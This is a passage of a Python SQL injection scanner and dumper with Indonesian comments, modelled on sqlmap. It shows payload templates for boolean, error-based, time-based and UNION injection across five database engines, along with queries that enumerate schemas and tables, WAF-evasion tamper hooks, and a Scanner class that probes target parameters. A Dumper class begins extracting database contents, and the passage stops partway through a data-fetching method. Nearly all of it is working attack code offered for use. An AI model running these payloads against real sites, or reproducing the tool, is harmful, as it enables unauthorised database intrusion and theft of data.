        {"true": "[P] OR [RND]=[RND][S]", "false": "[P] AND [RND]=[RND2][S]"},
        {"true": "[P] AND [RND] LIKE [RND][S]", "false": "[P] AND [RND] LIKE [RND2][S]"},
    ],
    "error": {
        "MySQL": [
            "[P] AND extractvalue(1,concat(0x7e,([Q]),0x7e))[S]",
            "[P] AND updatexml(1,concat(0x7e,([Q]),0x7e),1)[S]",
        ],
        "PostgreSQL": ["[P] AND [RND]=cast(([Q]) as numeric)[S]"],
        "Microsoft SQL Server": ["[P] AND [RND]=convert(int,([Q]))[S]"],
        "Oracle": ["[P] AND [RND]=ctxsys.drithsx.sn(1,([Q]))[S]"],
        "SQLite": ["[P] AND [RND]=([Q])[S]"],
    },
    "time": {
        "MySQL": ["[P] AND SLEEP([SLEEP])[S]", "[P] OR SLEEP([SLEEP])[S]"],
        "PostgreSQL": ["[P] AND [RND]=(SELECT [RND] FROM PG_SLEEP([SLEEP]))[S]"],
        "Microsoft SQL Server": ["[P] WAITFOR DELAY '0:0:[SLEEP]'[S]"],
        "Oracle": ["[P] AND [RND]=DBMS_PIPE.RECEIVE_MESSAGE('[STR]',[SLEEP])[S]"],
        "SQLite": ["[P] AND [RND]=(SELECT COUNT(*) FROM sqlite_master,sqlite_master,sqlite_master)[S]"],
    },
    "union": {
        "max_columns": 25,
        "orderby": "[P] ORDER BY [N][S]",
        "union_null": "[P] UNION ALL SELECT [COLS][S]",
        "union_marked": "[P] UNION ALL SELECT [MARKEDCOLS][S]",
    },
    "enum_queries": {
        "MySQL": {
            "banner": "version()", "current_user": "current_user()",
            "current_db": "database()", "hostname": "@@hostname",
            "dbs": "(SELECT group_concat(schema_name SEPARATOR 0x7c) FROM information_schema.schemata)",
            "tables": "(SELECT group_concat(table_name SEPARATOR 0x7c) FROM information_schema.tables WHERE table_schema=0x[DB])",
            "columns": "(SELECT group_concat(column_name SEPARATOR 0x7c) FROM information_schema.columns WHERE table_schema=0x[DB] AND table_name=0x[TBL])",
            "count": "(SELECT count(*) FROM [DB].[TBL])",
        },
        "PostgreSQL": {
            "banner": "version()", "current_user": "current_user",
            "current_db": "current_database()", "hostname": "inet_server_addr()",
            "dbs": "(SELECT string_agg(datname,'|') FROM pg_database)",
            "tables": "(SELECT string_agg(table_name,'|') FROM information_schema.tables WHERE table_schema='public')",
            "columns": "(SELECT string_agg(column_name,'|') FROM information_schema.columns WHERE table_name='[TBL]')",
            "count": "(SELECT count(*) FROM [TBL])",
        },
        "Microsoft SQL Server": {
            "banner": "@@version", "current_user": "system_user",
            "current_db": "db_name()", "hostname": "host_name()",
            "dbs": "(SELECT STRING_AGG(name,'|') FROM master..sysdatabases)",
            "tables": "(SELECT STRING_AGG(name,'|') FROM [DB]..sysobjects WHERE xtype='U')",
            "columns": "(SELECT STRING_AGG(name,'|') FROM syscolumns WHERE id=object_id('[TBL]'))",
            "count": "(SELECT count(*) FROM [TBL])",
        },
        "Oracle": {
            "banner": "(SELECT banner FROM v$version WHERE rownum=1)",
            "current_user": "user", "current_db": "(SELECT global_name FROM global_name)",
            "hostname": "(SELECT host_name FROM v$instance)",
            "dbs": "(SELECT listagg(username,'|') WITHIN GROUP (ORDER BY username) FROM all_users)",
            "tables": "(SELECT listagg(table_name,'|') WITHIN GROUP (ORDER BY table_name) FROM all_tables)",
            "columns": "(SELECT listagg(column_name,'|') WITHIN GROUP (ORDER BY column_name) FROM all_tab_columns WHERE table_name='[TBL]')",
            "count": "(SELECT count(*) FROM [TBL])",
        },
        "SQLite": {
            "banner": "sqlite_version()", "current_user": "'sqlite'",
            "current_db": "'main'", "hostname": "'localhost'", "dbs": "'main'",
            "tables": "(SELECT group_concat(name,'|') FROM sqlite_master WHERE type='table')",
            "columns": "(SELECT group_concat(name,'|') FROM pragma_table_info('[TBL]'))",
            "count": "(SELECT count(*) FROM [TBL])",
        },
    },
}


def boundaries_for_level(level):
    bs = PAYLOADS.get("boundaries", [])
    sel = [b for b in bs if b.get("level", 1) <= level]
    if not sel:
        sel = [{"prefix": "", "suffix": ""}]
    if CONF.get("prefix") is not None or CONF.get("suffix") is not None:
        sel = [{"prefix": CONF.get("prefix") or "",
                "suffix": CONF.get("suffix") if CONF.get("suffix") is not None else "-- -"}]
    return sel

try:
    DATA_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "data")
    _pf = os.path.join(DATA_DIR, "payloads.json")
    if os.path.exists(_pf):
        with open(_pf, "r", encoding="utf-8") as _f:
            PAYLOADS = json.load(_f)
    else:
        PAYLOADS = DEFAULT_PAYLOADS
except Exception:
    PAYLOADS = DEFAULT_PAYLOADS


def render(template, prefix="", suffix="", rnd=None, rnd2=None, q="", sleep=None,
           cols="", marked="", delim="", strval=""):
    t = template
    if rnd is None:
        rnd = rnd_int()
    if rnd2 is None:
        rnd2 = rnd + rnd_int(1, 50)
    reps = {
        "[P]": prefix, "[S]": suffix, "[RND]": str(rnd), "[RND2]": str(rnd2),
        "[Q]": q, "[SLEEP]": str(sleep if sleep is not None else CONF.get("sleep", 5)),
        "[COLS]": cols, "[MARKEDCOLS]": marked, "[DELIM]": delim, "[STR]": strval or rnd_str(),
    }
    for k, v in reps.items():
        t = t.replace(k, v)
    return t


def apply_tamper(payload):
    tp = CONF.get("tamper")
    if tp:
        try:
            sys.path.insert(0, DATA_DIR)
            import tamper as TAMPER
            return TAMPER.apply_chain(payload, tp)
        except Exception as e:
            dbg("tamper gagal: %s" % e)
    return payload


# ---------------------------------------------------------------------------
# Deteksi error DBMS
# ---------------------------------------------------------------------------
ERRORS = {
    "MySQL": [r"SQL syntax.*MySQL", r"Warning.*mysql_.*", r"MySQL Query fail.*", r"SQL syntax.*MariaDB server",
              r"XPATH syntax error:", r"Duplicate entry .* for key", r"Invalid use of group function"],
    "PostgreSQL": [r"PostgreSQL.*ERROR", r"Warning.*\Wpg_.*", r"Warning.*PostgreSQL",
                   r"invalid input syntax for (?:type )?(?:integer|numeric)"],
    "Microsoft SQL Server": [r"OLE DB.* SQL Server", r"(\W|\A)SQL Server.*Driver", r"Warning.*odbc_.*",
                             r"Warning.*mssql_", r"Msg \d+, Level \d+, State \d+",
                             r"Unclosed quotation mark after the character string",
                             r"Conversion failed when converting",
                             r"Microsoft OLE DB Provider for ODBC Drivers"],
    "Microsoft Access": [r"Microsoft Access Driver", r"Access Database Engine",
                         r"Microsoft JET Database Engine", r".*Syntax error.*query expression"],
    "Oracle": [r"\bORA-[0-9][0-9][0-9][0-9]", r"Oracle error", r"Warning.*oci_.*",
               "Microsoft OLE DB Provider for Oracle"],
    "IBM DB2": [r"CLI Driver.*DB2", r"DB2 SQL error"],
    "SQLite": [r"SQLite/JDBCDriver", r"System.Data.SQLite.SQLiteException"],
    "Informix": [r"Warning.*ibase_.*", r"com.informix.jdbc"],
    "Sybase": [r"Warning.*sybase.*", r"Sybase message"],
}

ERR_RE = {}
for _dbms, _rl in ERRORS.items():
    ERR_RE[_dbms] = [re.compile(r, re.I) for r in _rl]


def match_dbms_error(text):
    if not text:
        return None, None
    for dbms, regs in ERR_RE.items():
        for rg in regs:
            if rg.search(text):
                return dbms, rg.pattern
    return None, None


def is_blocked(resp):
    if resp is None or not resp.ok:
        return False
    # 500 jangan dianggap blocked karena itu indikator SQLi (blank page)
    if resp.status in (403, 406, 419, 429, 501, 999):
        return True
    return False


def detect_waf_vendor(resp):
    if resp is None:
        return None
    hay = (resp.text[:6000] + " " + " ".join("%s:%s" % (k, v) for k, v in resp.headers.items())).lower()
    for vendor, sigs in (CONF.get("waf_vendors", {}) or {}).items():
        for s in sigs:
            if s.lower() in hay:
                return vendor
    return None


# ---------------------------------------------------------------------------
# Scanner inti (deteksi cepat ala security77/psqli-pro + fallback sqlmap)
# ---------------------------------------------------------------------------
class Scanner:
    def __init__(self, req):
        self.req = req
        self.waf_vendor = None
        self.waf_on = False

    def baseline(self, point):
        b1 = self.req.send(point, point.value)
        b2 = self.req.send(point, point.value)
        stab = ratio(b1.ntext, b2.ntext) if (b1.ok and b2.ok) else 1.0
        times = [x.elapsed for x in (b1, b2) if x.ok]
        base_t = (sum(times) / len(times)) if times else 0.0
        return b1, stab, base_t

    @staticmethod
    def _blank_baseline(base):
        return bool(base and base.ok and base.status == 200 and is_blank_text(base.text))

    def _probe_change(self, base, r):
        """Deteksi perubahan drastis: blank, error 5xx/4xx, shrink, atau unblank."""
        base_blank = is_blank_text(base.text)
        r_blank = is_blank_text(r.text)
        if base.status == 200:
            if r.status >= 500:
                return "http-%d" % r.status
            if not base_blank and r_blank:
                return "blank"
            if base_blank and not r_blank:
                return "unblank"
            if base.length > 0 and r.length < base.length * 0.35 and base.length >= 10:
                return "shrink"
            if base.length >= 10 and base.ntext and ratio(base.ntext, r.ntext) < 0.35:
                return "content"
        elif r.status != base.status:
            return "status-%d" % r.status
        return None

    def _probe_repaired(self, base, r2):
        if not r2.ok:
            return False
        base_blank = is_blank_text(base.text)
        r2_blank = is_blank_text(r2.text)
        if base_blank:
            if r2_blank:
                return True
            return (r2.status == base.status and
                    abs(r2.length - base.length) <= max(16, base.length * 0.2))
        # baseline normal tapi respons perbaikan masih blank -> bukan repaired
        if r2_blank:
            return False
        if r2.status >= 500:
            return False
        if base.status == 200 and r2.status != 200:
            return False
        if abs(r2.length - base.length) <= max(base.length * 0.2, 200):
            return True
        return ratio(base.ntext, r2.ntext) >= 0.85

    def heuristic(self, point, base):
        probes = PAYLOADS.get("heuristic_probes", ["'", '"', "')"])
        if CONF.get("blitz"):
            probes = probes[:3]
        found = None
        for p in probes:
            r = self.req.send(point, point.value + p)
            if not r.ok:
                continue
            log_inject(point, p, r, "heuristik")
            if is_blocked(r):
                self.waf_on = True
                self.waf_vendor = detect_waf_vendor(r) or self.waf_vendor
                continue
            dbms, pat = match_dbms_error(r.text)
            if dbms and not match_dbms_error(base.text)[0]:
                return ("error", dbms, p, r)
            why = self._probe_change(base, r)
            if not why:
                continue
            r2 = self.req.send(point, point.value + p + p)
            if r2.ok:
                log_inject(point, p + p, r2, "heuristik-repair")
            if self._probe_repaired(base, r2):
                good("%s [BLANK PAGE + REPAIR] kandidat kuat SQLi (probe %r, perubahan=%s)" %
                     (point.label(), p, why))
                return ("blank", None, p, r)
            if not found:
                found = ("blank_weak", None, p, r)
                warn("%s [BLANK PAGE] kemungkinan SQLi (probe %r, perubahan=%s)" %
                     (point.label(), p, why))
        return found

    def boolean(self, point, base, stab, prefix, suffix):
        thresh = max(0.88, stab - 0.03)
        for pair in PAYLOADS.get("boolean", []):
            if isinstance(pair, dict):
                t_tmpl, f_tmpl = pair.get("true"), pair.get("false")
            else:
                t_tmpl, f_tmpl = pair
            if not t_tmpl or not f_tmpl:
                continue
            rnd = rnd_int()
            rnd2 = rnd
            while rnd2 == rnd:
                rnd2 = rnd_int()
            tp = apply_tamper(render(t_tmpl, prefix, suffix, rnd=rnd, rnd2=rnd2))
            fp = apply_tamper(render(f_tmpl, prefix, suffix, rnd=rnd, rnd2=rnd2))
            rt = self.req.send(point, point.value + tp)
            rf = self.req.send(point, point.value + fp)
            log_inject(point, tp, rt, "boolean-TRUE",
                       "prefix=%r suffix=%r" % (prefix, suffix))
            log_inject(point, fp, rf, "boolean-FALSE",
                       "prefix=%r suffix=%r" % (prefix, suffix))
            if not (rt.ok and rf.ok):
                continue
            if is_blocked(rt) or is_blocked(rf):
                self.waf_on = True
                continue
            s_bt = ratio(base.ntext, rt.ntext)
            s_bf = ratio(base.ntext, rf.ntext)
            s_tf = ratio(rt.ntext, rf.ntext)
            diff_len = abs(len(rt.text) - len(rf.text))
            base_blank = is_blank_text(base.text)
            rt_blank = is_blank_text(rt.text)
            rf_blank = is_blank_text(rf.text)
            if base_blank:
                cond = ((rt_blank != rf_blank) or
                        (s_tf < 0.985 and diff_len > 20) or
                        (rt.status != rf.status))
            else:
                cond = (s_tf < 0.985) and ((s_bt - s_bf) >= 0.04 or diff_len > max(20, len(base.text) * 0.02))
            if not cond:
                continue
            rt2 = self.req.send(point, point.value + tp)
            if not rt2.ok:
                continue
            if base_blank:
                if rt_blank:
                    confirmed = is_blank_text(rt2.text)
                else:
                    confirmed = (not is_blank_text(rt2.text)) and (
                        ratio(rt.ntext, rt2.ntext) >= 0.80 or
                        abs(len(rt2.text) - len(rt.text)) <= max(50, len(rt.text) * 0.2))
            else:
                confirmed = ratio(base.ntext, rt2.ntext) >= min(thresh, 0.90)
            if confirmed:
                return dict(prefix=prefix, suffix=suffix,
                            payload=point.value + tp, true=tp, false=fp,
                            s_bt=round(s_bt, 3), s_bf=round(s_bf, 3))
        return None

    def error_based(self, point, base, prefix, suffix, dbms_hint=None):
        baseline_dbms = match_dbms_error(base.text)[0]
        edict = PAYLOADS.get("error", {})
        order = []
        for hint in (dbms_hint, CONF.get("dbms")):
            if hint and hint in edict and hint not in order:
                order.append(hint)
        order += [d for d in edict.keys() if d not in order]
        for dbms in order:
            templates = edict.get(dbms) or []
            if CONF.get("blitz") and len(templates) > 1:
                templates = templates[:1]
            for tmpl in templates:
                q = "SELECT %d" % rnd_int()
                pl = apply_tamper(render(tmpl, prefix, suffix, q=q))
                r = self.req.send(point, point.value + pl)
                if not r.ok:
                    continue
                log_inject(point, pl, r, "error-based/" + dbms,
                           "prefix=%r suffix=%r" % (prefix, suffix))
                if is_blocked(r):
                    self.waf_on = True
                    continue
                d2, pat = match_dbms_error(r.text)
                if d2 and d2 != "Generic" and d2 != baseline_dbms:
                    return dict(prefix=prefix, suffix=suffix,
                                payload=point.value + pl, template=tmpl,
                                dbms=d2, pattern=pat)
                if d2 == "Generic" and not baseline_dbms:
                    return dict(prefix=prefix, suffix=suffix,
                                payload=point.value + pl, template=tmpl,
                                dbms=dbms, pattern=pat, weak=True)
        return None

    def _time_order(self, dbms_hint=None):
        tdict = PAYLOADS.get("time", {})
        order = []
        for hint in (dbms_hint, CONF.get("dbms")):
            if hint and hint in tdict and hint not in order:
                order.append(hint)
        order += [d for d in tdict.keys() if d not in order]
        return tdict, order

    def time_based(self, point, base_t, prefix, suffix, dbms_hint=None):
        if CONF.get("blitz"):
            return None
        tdict, order = self._time_order(dbms_hint)
        T1 = max(2, int(CONF.get("sleep", 5) or 5))
        T2 = min(T1 * 2, 14)
        if base_t >= T1 * 0.6:
            dbg("baseline lambat (%.2fs), time-based tidak andal" % base_t)
            return None
        for dbms in order:
            templates = tdict.get(dbms) or []
            if not CONF.get("thorough"):
                templates = templates[:1]
            for tmpl in templates:
                pl = apply_tamper(render(tmpl, prefix, suffix, sleep=T1))
                r = self.req.send(point, point.value + pl)
                log_inject(point, pl, r, "time-based/" + dbms,
                           "delay=%ss" % T1)
                if not r.ok or r.elapsed < T1 * 0.85:
                    continue
                pl2 = apply_tamper(render(tmpl, prefix, suffix, sleep=T2))
                r2 = self.req.send(point, point.value + pl2)
                log_inject(point, pl2, r2, "time-based-konfirmasi/" + dbms,
                           "delay=%ss" % T2)
                if r2.ok and r2.elapsed >= T2 * 0.85 and (r2.elapsed - r.elapsed) >= T1 * 0.6:
                    return dict(prefix=prefix, suffix=suffix,
                                payload=point.value + pl, template=tmpl,
                                dbms=dbms, delay=T1)
        return None

    def time_based_multi(self, point, base_t, bnds, dbms_hint=None):
        """Uji time-based untuk semua boundary/DBMS sekaligus agar scan tetap cepat."""
        if CONF.get("blitz"):
            return None
        tdict, order = self._time_order(dbms_hint)
        T1 = max(2, int(CONF.get("sleep", 5) or 5))
        T2 = min(T1 * 2, 14)
        if base_t >= T1 * 0.6:
            dbg("baseline lambat (%.2fs), time-based tidak andal" % base_t)
            return None
        cands, seen = [], set()
        for b in bnds:
            prefix, suffix = b.get("prefix", ""), b.get("suffix", "")
            for dbms in order:
                templates = tdict.get(dbms) or []
                if not templates:
                    continue
                if not CONF.get("thorough"):
                    templates = templates[:1]
                for tmpl in templates:
                    key = (prefix, suffix, dbms, tmpl)
                    if key in seen:
                        continue
                    seen.add(key)
                    pl = apply_tamper(render(tmpl, prefix, suffix, sleep=T1))
                    cands.append((prefix, suffix, dbms, tmpl, pl))
        if not cands:
            return None

        def probe(c):
            prefix, suffix, dbms, tmpl, pl = c
            r = self.req.send(point, point.value + pl)
            log_inject(point, pl, r, "time-based/" + dbms,
                       "delay=%ss prefix=%r suffix=%r" % (T1, prefix, suffix))
            return c, r

        th = max(1, int(CONF.get("threads", 10) or 10))
        hits = []
        try:
            if th > 1 and len(cands) > 1:
                with ThreadPoolExecutor(max_workers=min(th, len(cands))) as ex:
                    for c, r in ex.map(probe, cands):
                        if r.ok and r.elapsed >= T1 * 0.85:
                            hits.append((c, r))
            else:
                for c in cands:
                    c2, r = probe(c)
                    if r.ok and r.elapsed >= T1 * 0.85:
                        hits.append((c2, r))
        except Exception as e:
            dbg("time-based paralel gagal: %s" % e)
        hits.sort(key=lambda cr: cr[1].elapsed, reverse=True)
        for (prefix, suffix, dbms, tmpl, pl), r in hits[:5]:
            pl2 = apply_tamper(render(tmpl, prefix, suffix, sleep=T2))
            r2 = self.req.send(point, point.value + pl2)
            log_inject(point, pl2, r2, "time-based-konfirmasi/" + dbms,
                       "delay=%ss" % T2)
            if r2.ok and r2.elapsed >= T2 * 0.85 and (r2.elapsed - r.elapsed) >= T1 * 0.6:
                return dict(prefix=prefix, suffix=suffix,
                            payload=point.value + pl, template=tmpl,
                            dbms=dbms, delay=T1)
        return None

    def union_based(self, point, base, prefix, suffix, dbms_hint=None):
        u = PAYLOADS.get("union", {})
        maxcols = int(u.get("max_columns", 25))
        if not CONF.get("thorough"):
            maxcols = min(maxcols, 12)
        ob = u.get("orderby", "[P] ORDER BY [N][S]")
        ncols = None
        last_ok = None
        for n in range(1, maxcols + 1):
            pl = apply_tamper(ob.replace("[P]", prefix).replace("[S]", suffix).replace("[N]", str(n)))
            r = self.req.send(point, point.value + pl)
            if not r.ok:
                break
            log_inject(point, pl, r, "union-orderby",
                       "n=%d prefix=%r suffix=%r" % (n, prefix, suffix))
            if is_blocked(r):
                self.waf_on = True
                break
            d, _ = match_dbms_error(r.text)
            changed = (r.status >= 500) or (ratio(base.ntext, r.ntext) < 0.90)
            if d or changed:
                ncols = last_ok
                break
            last_ok = n
        if ncols is None and last_ok:
            ncols = last_ok
        tried = [ncols] if ncols else []
        tried += [c for c in range(1, min(maxcols, 12) + 1) if c not in tried]
        markbase = rnd_str(5)
        for n in tried:
            if not n or n <= 0:
                continue
            marks = ["S77%s%dS77" % (markbase, i) for i in range(n)]
            cols = ",".join("'%s'" % m for m in marks)
            tmpl = u.get("union_null", "[P] UNION ALL SELECT [COLS][S]")
            pl = apply_tamper(render(tmpl, prefix, suffix, cols=cols))
            r = self.req.send(point, point.value + pl)
            if not r.ok:
                continue
            log_inject(point, pl, r, "union-cari-kolom", "n=%d" % n)
            if is_blocked(r):
                self.waf_on = True
                continue
            for idx, m in enumerate(marks, start=1):
                if m in r.text:
                    good("%s marker UNION ditemukan di kolom #%d (n=%d)" %
                         (point.label(), idx, n))
                    return dict(prefix=prefix, suffix=suffix, cols=n, ncols=n,
                                vis=idx, mark=m, payload=point.value + pl,
                                dbms=dbms_hint or CONF.get("dbms"))
        return None

    def _parallel_boundaries(self, bnds, fn):
        th = int(CONF.get("threads", 10) or 10)
        if th <= 1 or len(bnds) <= 1:
            for b in bnds:
                try:
                    r = fn(b)
                except Exception as e:
                    dbg("boundary error: %s" % e)
                    r = None
                if r:
                    return r
            return None
        with ThreadPoolExecutor(max_workers=min(th, len(bnds))) as ex:
            futs = {ex.submit(fn, b): b for b in bnds}
            result = None
            for f in as_completed(futs):
                try:
                    r = f.result()
                except Exception as e:
                    dbg("boundary thread error: %s" % e)
                    r = None
                if r and result is None:
                    result = r
                    for other in futs:
                        other.cancel()
            return result

    def scan_point(self, point):
        techs = set(CONF.get("technique", "BEUSTQ").upper())
        info("Menguji %s" % C.c(C.W, point.label()))
        base, stab, base_t = self.baseline(point)
        if not base.ok:
            err("Tidak ada respons baseline untuk %s, lewati titik ini" % point.label())
            return None
        dbg("baseline status=%s len=%s stab=%.3f time=%.2fs title=%r" %
            (base.status, base.length, stab, base_t, base.title))
        if stab < 0.86:
            warn("Halaman cukup dinamis (stabilitas %.2f) — boolean dilonggarkan, andalkan error/union/time" % stab)

        finding = Finding(point)
        dbms_hint = CONF.get("dbms")
        h = self.heuristic(point, base)
        if h:
            kind, dbms, probe, r = h
            if kind == "error" and dbms:
                finding.dbms = dbms_hint or dbms
                good("%s tampaknya INJECTABLE — muncul error %s saat probe %r" %
                     (point.label(), C.c(C.Y, dbms), probe))
            elif kind == "blank":
                good("%s: halaman blank/berubah drastis saat probe %r (kandidat kuat SQLi)" %
                     (point.label(), probe))
            else:
                warn("%s: halaman blank/berubah saat probe %r (kandidat SQLi)" %
                     (point.label(), probe))

        bnds = boundaries_for_level(CONF.get("level", 1) or 1)
        thorough = bool(CONF.get("thorough"))
        blitz = bool(CONF.get("blitz"))

        # Fase 1: error-based
        if "E" in techs:
            res = self._parallel_boundaries(
                bnds, lambda b: self.error_based(point, base, b["prefix"], b["suffix"],
                                                 finding.dbms or dbms_hint))
            if res:
                finding.add("E", **res)
                finding.dbms = finding.dbms or res.get("dbms")
                good("%s rentan: %s (%s) prefix=%r suffix=%r" %
                     (point.label(), C.c(C.G, TECH_NAME["E"]),
                      C.c(C.Y, res.get("dbms")), res["prefix"], res["suffix"]))

        if blitz:
            if finding.vulnerable():
                return finding
            if h and h[0] in ("blank", "blank_weak"):
                finding.add("H", prefix="", suffix="", payload=point.value + h[2],
                            note="blank/error page")
                return finding
            if self._blank_baseline(base):
                good("%s: halaman baseline blank — kandidat SQLi (blank-page detection)" %
                     point.label())
                finding.add("H", prefix="", suffix="", payload=point.value,
                            note="blank baseline page")
                return finding
            info("%s tidak terdeteksi di mode blitz" % point.label())
            return None

        # Fase 2: UNION-based (paralel antar boundary)
        if "U" in techs:
            res = self._parallel_boundaries(
                bnds, lambda b: self.union_based(point, base, b["prefix"], b["suffix"],
                                                 finding.dbms or dbms_hint))
            if res:
                finding.add("U", **res)
                good("%s rentan: %s — %d kolom, kolom tampil #%d" %
                     (point.label(), C.c(C.G, TECH_NAME["U"]),
                      res["cols"], res["vis"]))

        # Fase 3: boolean-based blind (bila belum ada teknik kuat / mode thorough)
        if "B" in techs and (thorough or not finding.vulnerable()):
            res = self._parallel_boundaries(
                bnds, lambda b: self.boolean(point, base, stab, b["prefix"], b["suffix"]))
            if res:
                finding.add("B", **res)
                good("%s rentan: %s prefix=%r suffix=%r (sim true=%.2f/false=%.2f)" %
                     (point.label(), C.c(C.G, TECH_NAME["B"]), res["prefix"], res["suffix"],
                      res["s_bt"], res["s_bf"]))

        # Fase 4: time-based blind (paralel; biasanya hanya jika teknik lain nihil)
        if "T" in techs and (thorough or not finding.vulnerable()):
            res = self.time_based_multi(point, base_t, bnds, finding.dbms or dbms_hint)
            if res:
                finding.add("T", **res)
                finding.dbms = finding.dbms or res.get("dbms")
                good("%s rentan: %s (%s) delay=%ss" %
                     (point.label(), C.c(C.G, TECH_NAME["T"]),
                      C.c(C.Y, res.get("dbms")), res["delay"]))

        if finding.vulnerable():
            return finding
        if h and h[0] in ("blank", "blank_weak"):
            finding.add("H", prefix="", suffix="", payload=point.value + h[2],
                        note="blank/error page")
            return finding
        if self._blank_baseline(base):
            good("%s: halaman baseline blank — kandidat SQLi (blank-page detection)" %
                 point.label())
            finding.add("H", prefix="", suffix="", payload=point.value,
                        note="blank baseline page")
            return finding
        info("%s tidak terbukti rentan" % point.label())
        return None


# ---------------------------------------------------------------------------
# Enumerasi & Dump DBMS (gaya sqlmap): union -> error -> boolean -> time
# ---------------------------------------------------------------------------
class Dumper:
    def __init__(self, req, point, finding):
        self.req = req
        self.point = point
        self.finding = finding
        self.f = finding
        self.dbms = normalize_dbms(finding.dbms or CONF.get("dbms") or "MySQL") or "MySQL"
        self.dia = dialect_for(self.dbms)
        enum_all = PAYLOADS.get("enum_queries", {})
        self.enum_q = enum_all.get(self.dbms) or enum_all.get("MySQL", {})
        self.results = {}
        self.page_url = current_target()
        self.page_html = ""
        self._prefix_cache = []
        self._asset_cache = {}
        self._load_file_fail = 0
        self._btrue_ntext = None
        self._fetch_cache = {}
        self.http_sess = requests.Session()
        try:
            self.http_sess.headers.update(req.base_headers)
            self.http_sess.cookies.update(req.session.cookies)
        except Exception:
            self.http_sess.headers.update({"User-Agent": UA})
        if getattr(req, "proxies", None):
            self.http_sess.proxies.update(req.proxies)

    # ---- helper teks / identifier -----------------------------------------
    @staticmethod
    def _safe_dir(name):
        s = re.sub(r'[\\/:*?"<>|\x00-\x1f]+', "_", str(name or "unknown")).strip(" .")
        return s[:120] or "unknown"

    @staticmethod
    def _split_list(v):
        if not v:
            return []
        return [x.strip() for x in re.split(r"[|]", str(v)) if x.strip()]

    def _is_blob_type(self, ctype):
        if not ctype:
            return False
        ct = str(ctype).upper()
        return any(bt in ct for bt in BINARY_TYPES)

    def _hexlit(self, text):
        return "0x" + to_hex(str(text))

    def _sql_str(self, text):
        s = str(text)
        if self.dbms in ("MySQL", "MariaDB"):
            return "0x" + to_hex(s)
        return "'" + s.replace("'", "''") + "'"

    _MYSQL_RESERVED = {
        "ADD", "ALL", "ALTER", "ANALYZE", "AND", "AS", "ASC", "BETWEEN", "BY", "CALL",
        "CASCADE", "CASE", "CHANGE", "CHECK", "COLLATE", "COLUMN", "CONDITION",
        "CONSTRAINT", "CONTINUE", "CONVERT", "CREATE", "CROSS", "CURRENT_DATE",
        "CURRENT_TIME", "CURRENT_TIMESTAMP", "CURRENT_USER", "CURSOR", "DATABASE",
        "DATABASES", "DECLARE", "DEFAULT", "DELAYED", "DELETE", "DESC", "DESCRIBE",
        "DISTINCT", "DISTINCTROW", "DIV", "DROP", "DUAL", "EACH", "ELSE", "ELSEIF",
        "ENCLOSED", "ESCAPED", "EXISTS", "EXIT", "EXPLAIN", "FALSE", "FETCH", "FOR",
        "FORCE", "FOREIGN", "FROM", "FULLTEXT", "GRANT", "GROUP", "HAVING", "HIGH_PRIORITY",
        "IF", "IGNORE", "IN", "INDEX", "INFILE", "INNER", "INSERT", "INTERVAL", "INTO",
        "IS", "JOIN", "KEY", "KEYS", "KILL", "LEADING", "LEAVE", "LEFT", "LIKE", "LIMIT",
        "LINEAR", "LINES", "LOAD", "LOCK", "LONG", "LOOP", "LOW_PRIORITY", "MASTER",
        "MATCH", "MAXVALUE", "MOD", "NATURAL", "NOT", "NO_WRITE_TO_BINLOG", "NULL",
        "NUMERIC", "ON", "OPTIMIZE", "OPTION", "OPTIONALLY", "OR", "ORDER", "OUTER",
        "OUTFILE", "PRECISION", "PRIMARY", "PROCEDURE", "PURGE", "RANGE", "READ", "REAL",
        "REFERENCES", "REGEXP", "RENAME", "REPEAT", "REPLACE", "REQUIRE", "RESTRICT",
        "RETURN", "REVOKE", "RIGHT", "RLIKE", "SCHEMA", "SCHEMAS", "SELECT", "SEPARATOR",
        "SET", "SHOW", "SONAME", "SPATIAL", "SPECIFIC", "SQL", "SQLEXCEPTION", "SQLSTATE",
        "SQLWARNING", "SSL", "STARTING", "STRAIGHT_JOIN", "TABLE", "TERMINATED", "THEN",
        "TO", "TRAILING", "TRIGGER", "TRUE", "UNDO", "UNION", "UNIQUE", "UNLOCK", "UNSIGNED",
        "UPDATE", "USAGE", "USE", "USING", "UTC_DATE", "UTC_TIME", "UTC_TIMESTAMP", "VALUES",
        "VARBINARY", "VARCHAR", "WHEN", "WHERE", "WHILE", "WITH", "WRITE", "XOR", "ZEROFILL",
        "WINDOW", "OVER", "RANK", "SYSTEM", "GROUPS", "RECURSIVE", "LATERAL", "CUME_DIST",
        "DENSE_RANK", "EMPTY", "EXCEPT", "FIRST_VALUE", "FUNCTION", "JSON_TABLE", "LAG",
        "LAST_VALUE", "LEAD", "NTH_VALUE", "NTILE", "OF", "PERCENT_RANK", "ROW", "ROWS",
        "ROW_NUMBER", "INTERSECT", "MEMBER", "ARRAY",
    }

    @classmethod
    def _mysql_simple_ident(cls, name):
        n = str(name)
        return bool(re.match(r"^[A-Za-z_][A-Za-z0-9_]*$", n)) and n.upper() not in cls._MYSQL_RESERVED

    def _qcol(self, name):
        n = str(name).replace("`", "``")
        if self.dbms in ("MySQL", "MariaDB"):
            if self._mysql_simple_ident(name):
                return str(name)
            return "`%s`" % n
        if self.dbms == "Microsoft SQL Server":
            return "[%s]" % str(name).replace("]", "]]")
        return '"%s"' % str(name).replace('"', '""')

    def _qtable(self, db, table):
        if self.dbms in ("MySQL", "MariaDB"):
            if db:
                d = str(db) if self._mysql_simple_ident(db) else "`%s`" % str(db).replace("`", "``")
                t = str(table) if self._mysql_simple_ident(table) else "`%s`" % str(table).replace("`", "``")
                return "%s.%s" % (d, t)
            return str(table) if self._mysql_simple_ident(table) else "`%s`" % str(table).replace("`", "``")
        if self.dbms == "Microsoft SQL Server":
            t = "[%s]" % str(table).replace("]", "]]")
            return ("[%s]..%s" % (str(db).replace("]", "]]"), t)) if db else t
        if self.dbms == "SQLite":
            return '"%s"' % str(table).replace('"', '""')
        return '"%s"' % str(table).replace('"', '""')

    # ---- teknik baca nilai ------------------------------------------------
    def fetch(self, query, note="", max_len=None, methods=None, use_cache=True):
        if query is None:
            return None
        techs = getattr(self.finding, "techniques", {}) or {}
        cache_key = (query, max_len, tuple(methods) if methods else None)
        if use_cache and cache_key in self._fetch_cache:
            return self._fetch_cache[cache_key]
        allowed = set(methods) if methods else None
        order = []
        if "U" in techs and (allowed is None or "union" in allowed):
            order.append(("union", self._via_union))
        if "E" in techs and (allowed is None or "error" in allowed):
            order.append(("error", lambda q: self._via_error(q, max_len=max_len)))
        if "B" in techs and (allowed is None or "blind-bool" in allowed):
            order.append(("blind-boolean", self._via_blind_bool))
